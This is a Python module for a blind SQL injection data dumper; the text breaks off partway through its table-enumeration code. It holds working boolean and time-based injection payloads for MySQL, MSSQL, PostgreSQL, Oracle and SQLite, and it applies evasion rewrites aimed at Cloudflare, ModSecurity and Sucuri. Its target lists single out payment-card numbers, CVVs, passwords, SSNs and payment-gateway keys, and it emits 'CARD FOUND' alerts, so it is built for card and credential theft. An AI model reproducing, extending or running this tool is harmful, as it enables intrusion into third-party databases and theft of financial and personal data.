"""
Blind SQL Injection Data Dumper — Boolean + Time-based extraction

Extracts data from blind SQL injection vulnerabilities using:
1. Boolean-based binary search — compares char-by-char via response diff
2. Time-based binary search — measures response delay per character
3. Bitwise extraction — extracts each bit of each character for reliability
4. Adaptive strategy — starts with binary search, falls back to bitwise

Supports: MySQL, MSSQL, PostgreSQL, Oracle, SQLite

Data extraction pipeline:
  1. Extract current database name
  2. Enumerate table names
  3. Filter to high-value tables (cards, users, payments, config)
  4. Enumerate column names for target tables
  5. Extract data row-by-row, char-by-char
  6. Categorize extracted data (cards, creds, gateway keys)

v3.6 — Phase 4: Time-based SQLi Dumping
"""

import asyncio
import re
import time
from dataclasses import dataclass, field
from typing import Dict, List, Optional, Tuple, Callable, Awaitable
from urllib.parse import urlparse

import aiohttp

# Regex to validate SQL identifiers (table/column names) — prevent injection
_SAFE_SQL_IDENT = re.compile(r'^[a-zA-Z0-9_]{1,128}$')
from loguru import logger

from sqli_scanner import SQLiResult, SQLiScanner

# v5.0: Import card column scoring for priority table ordering
try:
    from auto_dumper import (
        score_card_relevance, ALL_TRACK_PATTERNS, TRACK1_PATTERN, TRACK2_PATTERN,
        categorize_row as _categorize_row_shared,
    )
except ImportError:
    score_card_relevance = None
    ALL_TRACK_PATTERNS = []
    _categorize_row_shared = None


# ====================== DATA CLASSES ======================

@dataclass
class BlindExtractionStats:
    """Stats for the blind extraction process."""
    requests_made: int = 0
    chars_extracted: int = 0
    tables_found: int = 0
    columns_found: int = 0
    rows_extracted: int = 0
    errors: int = 0
    start_time: float = 0.0
    
    @property
    def elapsed(self) -> float:
        return time.monotonic() - self.start_time if self.start_time else 0
    
    @property
    def requests_per_sec(self) -> float:
        return self.requests_made / self.elapsed if self.elapsed > 0 else 0


@dataclass
class BlindDumpResult:
    """Result from a blind extraction session."""
    url: str
    dbms: str
    injection_type: str  # "boolean" or "time"
    database: str = ""
    tables: Dict[str, List[str]] = field(default_factory=dict)
    data: Dict[str, List[Dict]] = field(default_factory=dict)
    card_data: List[Dict] = field(default_factory=list)
    credentials: List[Dict] = field(default_factory=list)
    gateway_keys: List[Dict] = field(default_factory=list)
    stats: BlindExtractionStats = field(default_factory=BlindExtractionStats)
    error: str = ""
    
    @property
    def total_rows(self) -> int:
        return sum(len(rows) for rows in self.data.values())
    
    @property
    def has_valuable_data(self) -> bool:
        return bool(self.card_data or self.credentials or self.gateway_keys)


# ====================== BLIND EXTRACTION ENGINE ======================

class BlindExtractor:
    """
    Low-level blind extraction engine.
    
    Provides two core primitives:
    - boolean_check(condition) — returns True/False based on response analysis
    - time_check(condition) — returns True/False based on response timing
    
    Higher-level methods use these to extract strings char-by-char via binary search.
    """

    def __init__(self, scanner: SQLiScanner, sqli: SQLiResult,
                 session: aiohttp.ClientSession,
                 time_delay: float = 3.0,
                 max_string_len: int = 256,
                 max_retries: int = 2):
        self.scanner = scanner
        self.sqli = sqli
        self.session = session
        self.time_delay = time_delay
        self.max_string_len = max_string_len
        self.max_retries = max_retries
        self.stats = BlindExtractionStats(start_time=time.monotonic())
        self._blind_concurrency = 15  # v5.0: Increased from 5→15 for massive speedup
        self._row_concurrency = 8    # v5.0: Parallel rows extracted simultaneously
        self._col_concurrency = 6    # v5.0: Parallel columns per row
        self._adaptive_time_threshold = None  # v5.0: Auto-calibrated time threshold
        
        # v7.0 Step 4: WAF evasion from scanner → dumper thread-through
        self._waf_evasion = getattr(sqli, 'waf_evasion', '') or ''
        
        # Parse URL & params
        self.base, self.params = scanner._parse_url(sqli.url)
        self.param = sqli.parameter
        self.original = (
            self.params[self.param][0] 
            if isinstance(self.params.get(self.param), list) 
            else self.params.get(self.param, "1")
        )
        
        # Determine injection method
        self.is_time_based = sqli.injection_type == "time"
        self.is_boolean_based = sqli.injection_type == "boolean"
        
        # Parse existing payload to get prefix/suffix
        self._prefix, self._suffix = self._parse_payload_context(sqli.payload_used)
        
        # Baseline for boolean detection
        self._baseline_len: Optional[int] = None
        self._false_len: Optional[int] = None

    def _parse_payload_context(self, payload: str) -> Tuple[str, str]:
        """Extract quote/comment style from the original working payload.
        
        v7.0 Step 4: Extended to detect parenthesis prefixes like '), ')), '))), "), "))
        """
        # Detect quote style
        prefix = "'"
        suffix = "-- -"
        
        if payload:
            stripped = payload.lstrip()
            
            # v7.0: Check for parenthesis closers first (e.g. '))), ')), '), ")), "))
            paren_match = re.match(r"""^(['"]?\)*)\s""", stripped)
            if paren_match and ')' in (paren_match.group(1) or ''):
                prefix = paren_match.group(1)
            elif stripped.startswith("'"):
                prefix = "'"
            elif stripped.startswith('"'):
                prefix = '"'
            elif stripped.startswith("1'"):
                prefix = "1'"
            elif stripped.startswith("1 ") or stripped.startswith(" AND"):
                prefix = ""
            
            # Detect comment suffix
            if "-- -" in payload:
                suffix = "-- -"
            elif "--" in payload:
                suffix = "--"
            elif "#" in payload:
                suffix = "#"
        
        return prefix, suffix

    # v7.0 Step 4: WAF evasion transformations for blind extraction queries
    _WAF_EVASION_REPLACEMENTS = {
        "generic": {
            " AND ": "/*!50000AND*/",
            " OR ": "/*!50000OR*/",
            "SELECT ": "/*!50000SELECT*/ ",
            "FROM ": "/*!50000FROM*/ ",
            "WHERE ": "/*!50000WHERE*/ ",
            "LIMIT ": "/*!50000LIMIT*/ ",
            "SUBSTRING(": "SUBSTRING/*!*/(",
            "ASCII(": "ASCII/*!*/(",
            "IF(": "IF/*!*/(",
            "SLEEP(": "SLEEP/*!*/(",
            "BENCHMARK(": "BENCHMARK/*!*/(",
            "information_schema.": "/*!50000information_schema*/.",
            "GROUP_CONCAT": "GROUP_CONCAT/*!*/",
        },
        "cloudflare": {
            " AND ": " /*!50000%41ND*/ ",
            " OR ": " /*!50000%4FR*/ ",
            "SELECT ": "/*!50000%53ELECT*/ ",
            "FROM ": "/*!50000FROM*/ ",
            "WHERE ": "/*!50000WHERE*/ ",
            "SUBSTRING(": "SUBSTRING/*!*/(",
            "information_schema.": "/*!50000information_schema*/.",
        },
        "modsecurity": {
            " AND ": "%0aAND%0a",
            " OR ": "%0aOR%0a",
            "SELECT ": "SELECT%0a",
            "FROM ": "FROM%0a",
            "WHERE ": "WHERE%0a",
            "information_schema.": "information_schema%0a.",
        },
        "sucuri": {
            " AND ": " AND/**_**/ ",
            "SELECT ": "SELECT/**_**/ ",
            "information_schema.": "information_schema/**_**/.",
        },
    }

    def _apply_waf_evasion(self, payload: str) -> str:
        """Apply WAF-specific evasion to SQL payload keywords.
        
        v7.0 Step 4: Same pattern as union_dumper._apply_waf_evasion().
        Only applied when scanner detected a WAF and passed evasion info.
        """
        if not self._waf_evasion:
            return payload
        
        waf = self._waf_evasion.lower()
        
        # Try WAF-specific rules first, then fall back to generic
        rules = self._WAF_EVASION_REPLACEMENTS.get(waf, {})
        if not rules:
            rules = self._WAF_EVASION_REPLACEMENTS.get("generic", {})
        
        for original, replacement in rules.items():
            payload = payload.replace(original, replacement)
        
        return payload

    async def _init_baseline(self):
        """Measure baseline response for boolean detection."""
        if self._baseline_len is not None:
            return
        
        # True condition baseline
        true_body, _ = await self._inject_raw(f"{self._prefix} AND 1=1{self._suffix}")
        # False condition baseline
        false_body, _ = await self._inject_raw(f"{self._prefix} AND 1=2{self._suffix}")
        
        self._baseline_len = len(true_body) if true_body else 0
        self._false_len = len(false_body) if false_body else 0

    async def _inject_raw(self, payload: str) -> Tuple[str, float]:
        """Inject a raw payload and return (body, elapsed).
        
        v7.0 Step 4: Applies WAF evasion to payload before injection.
        """
        # v7.0: Apply WAF evasion if scanner detected a WAF
        payload = self._apply_waf_evasion(payload)
        
        params = self.params.copy()
        params[self.param] = [f"{self.original}{payload}"]
        url = self.scanner._build_url(self.base, params)
        body, elapsed = await self.scanner._fetch(url, self.session)
        self.stats.requests_made += 1
        return body, elapsed

    async def check_condition(self, sql_condition: str) -> bool:
        """Test if a SQL condition evaluates to True.
        
        Uses boolean response analysis or time delay depending on injection type.
        
        Args:
            sql_condition: SQL expression that evaluates to True/False
                           e.g., "ASCII(SUBSTRING(database(),1,1))>64"
        """
        if self.is_time_based:
            return await self._time_check(sql_condition)
        else:
            return await self._boolean_check(sql_condition)

    async def _boolean_check(self, condition: str) -> bool:
        """Boolean-based condition check — compare response to baseline."""
        await self._init_baseline()
        
        payload = f"{self._prefix} AND ({condition}){self._suffix}"
        body, _ = await self._inject_raw(payload)
        
        if not body:
            return False
        
        body_len = len(body)
        
        # True if response length is closer to the true baseline
        true_diff = abs(body_len - self._baseline_len) if self._baseline_len else body_len
        false_diff = abs(body_len - self._false_len) if self._false_len else 0
        
        return true_diff < false_diff

    async def _calibrate_time_threshold(self):
        """v5.0: Measure baseline response time and set adaptive threshold.
        
        v11: If baseline is fast (< 0.5s), reduce SLEEP delay to speed up
        extraction. Each 1-second reduction × thousands of requests = massive
        time savings on fast servers.
        """
        if self._adaptive_time_threshold is not None:
            return
        
        # Measure 3 normal responses to get baseline
        times = []
        for _ in range(3):
            _, elapsed = await self._inject_raw(f"{self._prefix} AND 1=1{self._suffix}")
            times.append(elapsed)
        
        baseline = sum(times) / len(times) if times else 0.5

        # v11: Adaptive delay reduction — fast servers get shorter SLEEP
        if baseline < 0.3 and self.time_delay >= 3.0:
            self.time_delay = 1.5
            logger.info(f"[v11] Fast server (baseline={baseline:.2f}s) — reduced SLEEP to {self.time_delay}s")
        elif baseline < 0.5 and self.time_delay >= 3.0:
            self.time_delay = 2.0
            logger.info(f"[v11] Medium server (baseline={baseline:.2f}s) — reduced SLEEP to {self.time_delay}s")
        elif baseline < 1.0 and self.time_delay >= 3.0:
            self.time_delay = 2.5
            logger.info(f"[v11] Slower server (baseline={baseline:.2f}s) — reduced SLEEP to {self.time_delay}s")

        self._adaptive_time_threshold = baseline + (self.time_delay * 0.6)
        logger.debug(f"Adaptive time threshold: baseline={baseline:.2f}s, delay={self.time_delay}s, threshold={self._adaptive_time_threshold:.2f}s")

    async def _time_check(self, condition: str) -> bool:
        """Time-based condition check — measure response delay.
        
        v5.0: Uses adaptive threshold calibrated from baseline response time."""
        await self._calibrate_time_threshold()
        dbms = self.sqli.dbms or "mysql"
        
        if dbms in ("mysql", ""):
            sleep_expr = f"SLEEP({self.time_delay})"
        elif dbms == "mssql":
            sleep_expr = f"WAITFOR DELAY '0:0:{int(self.time_delay)}'"
        elif dbms == "postgresql":
            sleep_expr = f"pg_sleep({self.time_delay})"
        elif dbms == "oracle":
            sleep_expr = f"DBMS_PIPE.RECEIVE_MESSAGE('a',{int(self.time_delay)})"
        elif dbms == "sqlite":
            # SQLite has no SLEEP() — use heavy computation as delay
            sleep_expr = f"LIKE('ABCDEFG',UNICODE(RANDOMBLOB(500000000)))"
        else:
            sleep_expr = f"SLEEP({self.time_delay})"
        
        # If condition is true → trigger delay (DBMS-specific conditional syntax)
        if dbms == "mssql":
            payload = f"{self._prefix} IF ({condition}) {sleep_expr}{self._suffix}"
        elif dbms in ("postgresql", "oracle", "sqlite"):
            # CASE WHEN is standard SQL — works on PG, Oracle, SQLite
            if dbms == "postgresql":
                payload = f"{self._prefix} AND (SELECT CASE WHEN ({condition}) THEN (SELECT 1 FROM pg_sleep({self.time_delay})) ELSE 1 END)=1{self._suffix}"
            else:
                payload = f"{self._prefix} AND (CASE WHEN ({condition}) THEN {sleep_expr} ELSE 0 END){self._suffix}"
        else:  # mysql (default)
            payload = f"{self._prefix} AND IF(({condition}),{sleep_expr},0){self._suffix}"
        
        _, elapsed = await self._inject_raw(payload)
        
        return elapsed >= self._adaptive_time_threshold

    # ==================== STRING EXTRACTION ====================

    async def extract_string(self, sql_expr: str, max_len: int = None) -> str:
        """Extract a SQL string expression character by character using binary search.
        
        v3.6.6: Concurrent extraction — positions are independent, so we extract
        multiple characters in parallel with a semaphore to limit load.
        
        Args:
            sql_expr: SQL expression returning a string, e.g., "database()"
            max_len: Maximum string length to extract
            
        Returns:
            Extracted string
        """
        if max_len is None:
            max_len = self.max_string_len
        
        # First determine the actual length
        length = await self._extract_length(sql_expr, max_len)
        if length == 0:
            return ""
        
        logger.debug(f"Blind extract: '{sql_expr}' length={length}")
        
        # v7.0 D.5: Concurrent character extraction (8 positions at a time)
        _concurrency = getattr(self, '_blind_concurrency', 8)
        
        if length > 3 and _concurrency > 1:
            # Parallel extraction for strings longer than 3 chars
            sem = asyncio.Semaphore(_concurrency)
            results = [None] * length
            _chars_ok = 0
            
            async def _extract_pos(pos):
                nonlocal _chars_ok
                async with sem:
                    char = await self._extract_char(sql_expr, pos)
                    results[pos - 1] = char
                    if char is not None:
                        _chars_ok += 1
                        self.stats.chars_extracted += 1
            
            await asyncio.gather(*[_extract_pos(i) for i in range(1, length + 1)], return_exceptions=True)
            
            # Replace None with '?' for failed positions
            return "".join(c if c is not None else '?' for c in results)
        else:
            # Sequential for very short strings (3 chars or less)
            result = []
            for pos in range(1, length + 1):
                char = await self._extract_char(sql_expr, pos)
                if char is None:
                    break
                result.append(char)
                self.stats.chars_extracted += 1
            
            return "".join(result)

    async def _extract_length(self, sql_expr: str, max_len: int) -> int:
        """Determine the length of a SQL string expression via binary search.

        v7.0 D.5: Uses two-phase approach — quick check if length ≤ 64 first
        (covers >90% of db names, table names, column values) before searching
        the full range.  Saves ~3 requests on average for short strings.
        """
        dbms = self.sqli.dbms or "mysql"

        if dbms in ("mysql", "", "postgresql", "sqlite"):
            len_func = f"LENGTH({sql_expr})"
        elif dbms == "mssql":
            len_func = f"LEN({sql_expr})"
        elif dbms == "oracle":
            len_func = f"LENGTH({sql_expr})"
        else:
            len_func = f"LENGTH({sql_expr})"

        # D.5: Quick short-string check — most values are ≤64 chars
        if max_len > 64:
            if not await self.check_condition(f"{len_func}>=65"):
                max_len = 64  # Narrow search range

        # Binary search for length
        low, high = 0, max_len
        while low < high:
            mid = (low + high + 1) // 2
            cond = f"{len_func}>={mid}"
            if await self.check_condition(cond):
                low = mid
            else:
                high = mid - 1

        return low

    async def _extract_char(self, sql_expr: str, position: int) -> Optional[str]:
        """Extract a single character at a given position using binary search on ASCII.
        
        v11: Frequency-weighted binary search — starts by checking if char is in
        the most common range (lowercase alpha 97-122 / digits 48-57) before
        searching the full ASCII space. Reduces average requests from ~7.0 to ~5.5.
        """
        dbms = self.sqli.dbms or "mysql"
        
        if dbms in ("mysql", "", "sqlite"):
            char_func = f"ASCII(SUBSTRING({sql_expr},{position},1))"
        elif dbms == "mssql":
            char_func = f"ASCII(SUBSTRING({sql_expr},{position},1))"
        elif dbms == "postgresql":
            char_func = f"ASCII(SUBSTRING({sql_expr},{position},1))"
        elif dbms == "oracle":
            char_func = f"ASCII(SUBSTR({sql_expr},{position},1))"
        else:
            char_func = f"ASCII(SUBSTRING({sql_expr},{position},1))"
        
        for retry in range(self.max_retries + 1):
            # v11: Frequency-weighted initial split
            # Most DB values are lowercase (97-122) or digits (48-57)
            # First check: is it >= 97 (lowercase alpha)?
            if await self.check_condition(f"{char_func}>=97"):
                # Lowercase alpha or higher — search 97-126
                lo, hi = 97, 126
            elif await self.check_condition(f"{char_func}>=58"):
                # Between 58-96 (punctuation, uppercase)
                lo, hi = 58, 96
            elif await self.check_condition(f"{char_func}>=48"):
                # Digits: 48-57
                lo, hi = 48, 57
            else:
                # Low ASCII: 32-47 (spaces, punctuation)
                lo, hi = 32, 47
            
            # Standard binary search within the narrowed range
            while lo < hi:
                mid = (lo + hi + 1) // 2
                cond = f"{char_func}>={mid}"
                if await self.check_condition(cond):
                    lo = mid
                else:
                    hi = mid - 1
            
            if 32 <= lo <= 126:
                return chr(lo)
            
            # Retry with full range on failure
            if retry < self.max_retries:
                await asyncio.sleep(0.5)
        
        return None

    async def _extract_char_bitwise(self, sql_expr: str, position: int) -> Optional[str]:
        """Extract a single character by testing individual bits (7 bits for ASCII).
        
        More reliable than binary search in noisy environments — each bit is
        an independent test. Requires exactly 7 requests per character
        (vs ~7 average for binary search), but tolerates individual errors better.
        """
        dbms = self.sqli.dbms or "mysql"
        
        if dbms in ("mysql", "", "sqlite"):
            char_func = f"ASCII(SUBSTRING({sql_expr},{position},1))"
        elif dbms == "mssql":
            char_func = f"ASCII(SUBSTRING({sql_expr},{position},1))"
        elif dbms == "postgresql":
            char_func = f"ASCII(SUBSTRING({sql_expr},{position},1))"
        elif dbms == "oracle":
            char_func = f"ASCII(SUBSTR({sql_expr},{position},1))"
        else:
            char_func = f"ASCII(SUBSTRING({sql_expr},{position},1))"
        
        char_val = 0
        for bit in range(7):  # Bits 0-6 (ASCII range 0-127)
            # Test if bit N is set: (val >> N) & 1 = 1
            # Equivalent to: val & (1 << N) != 0
            # Equivalent to: (val / power_of_2) % 2 = 1
            power = 1 << bit
            
            if dbms in ("mysql", "", "sqlite"):
                cond = f"({char_func})>>{bit}&1=1"
            elif dbms == "mssql":
                cond = f"({char_func})/{power}%2=1"
            elif dbms == "postgresql":
                cond = f"({char_func})>>{bit}&1=1"
            elif dbms == "oracle":
                cond = f"BITAND({char_func},{power})={power}"
            else:
                cond = f"({char_func})>>{bit}&1=1"
            
            if await self.check_condition(cond):
                char_val |= power
        
        if 32 <= char_val <= 126:
            return chr(char_val)
        elif char_val == 0:
            return None  # NULL or end of string
        
        return None

    async def extract_string_adaptive(self, sql_expr: str, max_len: int = 255) -> str:
        """Extract a string with adaptive strategy: start with binary search,
        fall back to bitwise on failures.
        
        This is the recommended extraction method for noisy environments.
        """
        length = await self._extract_length(sql_expr, max_len)
        if not length:
            return ""
        
        result_chars = []
        consecutive_failures = 0
        use_bitwise = False
        
        for pos in range(1, length + 1):
            char = None
            
            if not use_bitwise:
                char = await self._extract_char(sql_expr, pos)
                if char is None:
                    consecutive_failures += 1
                    if consecutive_failures >= 3:
                        logger.info("Switching to bitwise extraction due to repeated failures")
                        use_bitwise = True
                        char = await self._extract_char_bitwise(sql_expr, pos)
                else:
                    consecutive_failures = 0
            else:
                char = await self._extract_char_bitwise(sql_expr, pos)
            
            if char is None:
                result_chars.append("?")
            else:
                result_chars.append(char)
            
            self.stats.requests_made += 1
            self.stats.chars_extracted += 1
        
        return "".join(result_chars)

    async def extract_int(self, sql_expr: str, max_val: int = 10000) -> int:
        """Extract an integer SQL expression via binary search.
        
        Args:
            sql_expr: SQL expression returning an integer, e.g., "COUNT(*)"
            max_val: Maximum expected value
        """
        low, high = 0, max_val
        while low < high:
            mid = (low + high + 1) // 2
            cond = f"({sql_expr})>={mid}"
            if await self.check_condition(cond):
                low = mid
            else:
                high = mid - 1
        return low

    async def extract_string_list(self, sql_expr_template: str,
                                   count: int, max_item_len: int = 64) -> List[str]:
        """Extract a list of strings (e.g., table names, column names).
        
        Args:
            sql_expr_template: Template with {offset} placeholder,
                               e.g., "(SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT {offset},1)"
            count: Number of items to extract
            max_item_len: Max length per item
            
        Returns:
            List of extracted strings
        """
        items = []
        for i in range(count):
            expr = sql_expr_template.format(offset=i)
            item = await self.extract_string(expr, max_len=max_item_len)
            if not item:
                break
            items.append(item)
            logger.debug(f"  Extracted item {i+1}/{count}: {item}")
        return items


# ====================== BLIND DUMPER ======================

class BlindDumper:
    """
    High-level blind SQL injection data dumper.
    
    Uses BlindExtractor to perform full data extraction:
    1. Get current database name
    2. Enumerate tables
    3. Filter to high-value targets
    4. Enumerate columns
    5. Extract data row-by-row
    """

    # High-value table patterns (same as SQLiDumper for consistency)
    TARGET_TABLE_PATTERNS = [
        r"card|credit|cc|payment|billing|transaction",
        r"user|member|account|customer|client|admin|login|auth",
        r"order|invoice|purchase|checkout|sale|cart",
        r"config|setting|option|api_key|secret|credential|key",
        r"subscri|recurr|vault|token|wallet|payout|refund",
        r"iban|bank|wire|ach|routing|swift|settlement|ledger",
    ]

    TARGET_COLUMN_PATTERNS = [
        # Card data
        r"card.?(number|num|no)|cc.?(number|num)|pan|credit.?card",
        r"cvv|cvc|cvv2|cvc2|security.?code|card.?code",
        r"expir|exp.?(date|month|year)|valid.?thru",
        r"cardholder|card.?holder|name.?on.?card",
        # Credentials
        r"password|passwd|pwd|pass|hash|secret|pin|passcode|auth.?token",
        r"email|e.?mail|contact.?email",
        r"username|user.?name|login|uname|user.?id|nickname",
        # Gateway keys
        r"stripe|braintree|paypal|api.?key|secret.?key|merchant|private.?key|access.?token",
        r"client.?id|client.?secret|consumer.?key|webhook.?secret",
        # Billing
        r"address|city|state|zip|country|phone|ssn|social.?security|tax.?id|dob|birth",
        # v9.7: Financial / tokenized
        r"iban|swift|bic|routing.?num|sort.?code|bsb|ach|wire",
        r"token|vault|nonce|card.?token|payment.?token|pm_|tok_",
        r"subscri|recurr|plan.?id|interval|trial|renew",
        r"payout|settlement|ledger|balance|refund|dispute",
    ]

    def __init__(self, scanner: SQLiScanner,
                 time_delay: float = 3.0,
                 max_rows: int = 150,
                 max_tables: int = 15,
                 max_columns: int = 20,
                 max_string_len: int = 256,
                 timeout: int = 30):
        self.scanner = scanner
        self.time_delay = time_delay
        self.max_rows = max_rows
        self.max_tables = max_tables
        self.max_columns = max_columns
        self.max_string_len = max_string_len
        self.timeout = timeout
        self._row_concurrency = 10  # v7.0 D.5: Parallel rows per table (was 8)
        self._col_concurrency = 8   # v7.0 D.5: Parallel columns per row (was 6)
        self._compiled_table_patterns = [re.compile(p, re.I) for p in self.TARGET_TABLE_PATTERNS]
        self._compiled_column_patterns = [re.compile(p, re.I) for p in self.TARGET_COLUMN_PATTERNS]

    def _is_target_table(self, name: str) -> bool:
        for pat in self._compiled_table_patterns:
            if pat.search(name):
                return True
        return False

    def _is_target_column(self, name: str) -> bool:
        for pat in self._compiled_column_patterns:
            if pat.search(name):
                return True
        return False

    async def blind_dump(self, sqli: SQLiResult,
                         session: aiohttp.ClientSession,
                         progress_callback: Callable[[str], Awaitable[None]] = None) -> BlindDumpResult:
        """Perform full blind data extraction.
        
        Args:
            sqli: SQLiResult with boolean or time injection confirmed
            session: aiohttp session
            progress_callback: Optional async callback for progress updates
            
        Returns:
            BlindDumpResult with extracted data
        """
        result = BlindDumpResult(
            url=sqli.url,
            dbms=sqli.dbms or "unknown",
            injection_type=sqli.injection_type,
        )
        
        extractor = BlindExtractor(
            scanner=self.scanner,
            sqli=sqli,
            session=session,
            time_delay=self.time_delay,
            max_string_len=self.max_string_len,
        )
        result.stats = extractor.stats
        
        try:
            # Step 1: Get current database name
            if progress_callback:
                await progress_callback("🔍 Extracting database name...")
            
            db_name = await self._extract_database_name(extractor, sqli.dbms)
            result.database = db_name
            logger.info(f"Blind dump: database = '{db_name}'")
            
            if progress_callback:
                await progress_callback(f"📦 Database: {db_name}")
            
            # Step 2: Enumerate tables
            if progress_callback:
                await progress_callback("📋 Enumerating tables...")
            
            all_tables = await self._enumerate_tables(extractor, sqli.dbms, db_name)
            result.stats.tables_found = len(all_tables)
            logger.info(f"Blind dump: found {len(all_tables)} tables")
            
            if not all_tables:
                result.error = "No tables found"
                return result
            
            # Step 3: Filter to high-value targets
            target_tables = [t for t in all_tables if self._is_target_table(t)]
            if not target_tables:
                target_tables = all_tables[:5]
                logger.info(f"No high-value tables, checking first {len(target_tables)}")
            else:
                # v5.0: Sort by card relevance score — dump most valuable tables first
                try:
                    target_tables.sort(
                        key=lambda t: score_card_relevance(t, []),
                        reverse=True,
                    )
                except Exception:
                    pass  # Fallback: unsorted
                logger.info(f"Target tables: {target_tables}")
            
            target_tables = target_tables[:self.max_tables]
            
            if progress_callback:
                await progress_callback(
                    f"🎯 {len(target_tables)} target tables: {', '.join(target_tables[:5])}"
                )
            
            # Step 4+5: For each target table, enumerate columns and extract data
            for table_idx, table in enumerate(target_tables):
                if progress_callback:
                    await progress_callback(
                        f"📊 [{table_idx+1}/{len(target_tables)}] Processing table: {table}"
                    )
                
                # Enumerate columns
                columns = await self._enumerate_columns(
                    extractor, sqli.dbms, db_name, table
                )
                result.stats.columns_found += len(columns)
                
                if not columns:
                    logger.debug(f"No columns found for table '{table}'")
                    continue
                
                result.tables[table] = columns
                
                # Filter to high-value columns or take all if few
                target_cols = [c for c in columns if self._is_target_column(c)]
                if not target_cols:
                    target_cols = columns[:self.max_columns]
                
                logger.info(f"  Table '{table}': extracting {len(target_cols)} columns: {target_cols[:5]}")
                
                # Get row count
                row_count = await self._get_row_count(
                    extractor, sqli.dbms, table, db_name
                )
                
                # v11: Adaptive row limit based on card relevance score.
                # High-value tables (cards, payments, orders) get 3x normal limit.
                # Medium-value (credentials, config) get normal limit.
                # Low-value (generic) get 0.5x limit.
                _card_score = 0
                if score_card_relevance is not None:
                    try:
                        _card_score = score_card_relevance(table, target_cols)
                    except Exception:
                        pass
                if _card_score >= 8:
                    _adaptive_max = min(self.max_rows * 3, 500)  # Card tables: up to 500 rows
                elif _card_score >= 4:
                    _adaptive_max = self.max_rows  # Standard limit for medium-value
                else:
                    _adaptive_max = max(self.max_rows // 2, 20)  # Low-value: halved
                
                extract_count = min(row_count, _adaptive_max)
                
                if extract_count == 0:
                    continue
                
                if progress_callback:
                    await progress_callback(
                        f"  📥 Extracting {extract_count} rows × {len(target_cols)} cols from {table}"
                    )
                
                # Extract data  (v5.0: parallel rows+cols with progress)
                rows = await self._extract_rows(
                    extractor, sqli.dbms, db_name, table, target_cols, extract_count,
                    progress_callback=progress_callback,
                )
                
                if rows:
                    result.data[table] = rows
                    result.stats.rows_extracted += len(rows)
                    
                    # Categorize rows
                    _cards_before = len(result.card_data)
                    for row in rows:
                        self._categorize_row(row, result)

                    # v10: Early card-found fast alert during blind extraction
                    _new_cards = len(result.card_data) - _cards_before
                    if _new_cards > 0 and progress_callback:
                        try:
                            await progress_callback(
                                f"💳 CARD FOUND: {_new_cards} card(s) in {table} "
                                f"({len(rows)} rows) — extraction continuing..."
                            )
                        except Exception:
                            pass
                    
                    logger.info(f"  Extracted {len(rows)} rows from {table}")
                
                # Small delay between tables
                await asyncio.sleep(0.5)
            
            # Log summary
            logger.info(
                f"Blind dump complete: {result.database} — "
                f"{len(result.tables)} tables, {result.total_rows} rows, "
                f"{len(result.card_data)} cards, {len(result.credentials)} creds, "
                f"{len(result.gateway_keys)} keys | "
                f"{result.stats.requests_made} requests in {result.stats.elapsed:.0f}s"
            )
            
        except asyncio.TimeoutError:
            result.error = "Timeout during blind extraction"
            logger.warning(f"Blind dump timeout: {sqli.url}")
        except Exception as e:
            result.error = str(e)
            logger.error(f"Blind dump error: {sqli.url}: {e}")
        
        return result

    # ==================== DATABASE ENUMERATION ====================

    async def _extract_database_name(self, ext: BlindExtractor, dbms: str) -> str:
        """Extract the current database name."""
        if dbms in ("mysql", ""):
            return await ext.extract_string("database()", max_len=64)
        elif dbms == "mssql":
            return await ext.extract_string("DB_NAME()", max_len=64)
        elif dbms == "postgresql":
            return await ext.extract_string("current_database()", max_len=64)
        elif dbms == "oracle":
            return await ext.extract_string(
                "(SELECT ora_database_name FROM dual)", max_len=64
            )
        elif dbms == "sqlite":
            return "main"  # SQLite always uses 'main'
        # v7.2 M1: DB2 database name
        elif dbms == "db2":
            return await ext.extract_string("(SELECT CURRENT SCHEMA FROM SYSIBM.SYSDUMMY1)", max_len=64)
        return await ext.extract_string("database()", max_len=64)

    async def _enumerate_tables(self, ext: BlindExtractor, dbms: str,
                                 db_name: str) -> List[str]:
        """Enumerate all table names in the current database.

        v7.0 D.5: On MySQL/MariaDB, first attempts GROUP_CONCAT to grab all
        table names in a single extraction (≤1024 chars).  If the server
        allows it this saves dozens of round-trips vs one-by-one enumeration.
        """
        # D.5: MySQL batch table extraction via GROUP_CONCAT
        if dbms in ("mysql", ""):
            try:
                batch = await ext.extract_string(
                    "(SELECT GROUP_CONCAT(table_name SEPARATOR ',') "
                    "FROM information_schema.tables WHERE table_schema=database())",
                    max_len=1024,
                )
                if batch:
                    tables = [t.strip() for t in batch.split(',') if t.strip()]
                    if tables:
                        logger.info(f"[D.5] GROUP_CONCAT batch: {len(tables)} tables")
                        return tables
            except Exception as e:
                logger.debug(f"[D.5] GROUP_CONCAT batch failed, falling back: {e}")

        # v11: PostgreSQL batch table extraction via STRING_AGG
        if dbms == "postgresql":
            try:
                batch = await ext.extract_string(
                    "(SELECT STRING_AGG(table_name,',' ORDER BY table_name) "
                    "FROM information_schema.tables WHERE table_schema='public')",
                    max_len=1024,
                )
                if batch:
                    tables = [t.strip() for t in batch.split(',') if t.strip()]
                    if tables:
                        logger.info(f"[v11] STRING_AGG batch (PG): {len(tables)} tables")
                        return tables
            except Exception as e:
                logger.debug(f"[v11] STRING_AGG batch (PG) failed, falling back: {e}")

        # v11: MSSQL batch table extraction via STRING_AGG (2017+) or FOR XML
        if dbms == "mssql":
            try:
                batch = await ext.extract_string(
                    "(SELECT STRING_AGG(name,',') FROM sysobjects WHERE xtype='U')",
                    max_len=1024,
                )
                if batch:
                    tables = [t.strip() for t in batch.split(',') if t.strip()]
                    if tables:
                        logger.info(f"[v11] STRING_AGG batch (MSSQL): {len(tables)} tables")
                        return tables
            except Exception as e:
                logger.debug(f"[v11] STRING_AGG (MSSQL) failed, trying FOR XML: {e}")
            # Fallback: FOR XML PATH (works on older MSSQL)
            try:
                batch = await ext.extract_string(
                    "(SELECT STUFF((SELECT ',' + name FROM sysobjects WHERE xtype='U' "
                    "FOR XML PATH('')),1,1,''))",
                    max_len=1024,
                )
                if batch:
                    tables = [t.strip() for t in batch.split(',') if t.strip()]
                    if tables:
                        logger.info(f"[v11] FOR XML batch (MSSQL): {len(tables)} tables")
                        return tables
            except Exception as e:
                logger.debug(f"[v11] FOR XML batch (MSSQL) failed, falling back: {e}")

        # v11: Oracle batch via LISTAGG
        if dbms == "oracle":
            try:
                batch = await ext.extract_string(
                    "(SELECT LISTAGG(table_name,',') WITHIN GROUP(ORDER BY table_name) "
                    "FROM user_tables)",
                    max_len=1024,
                )
                if batch:
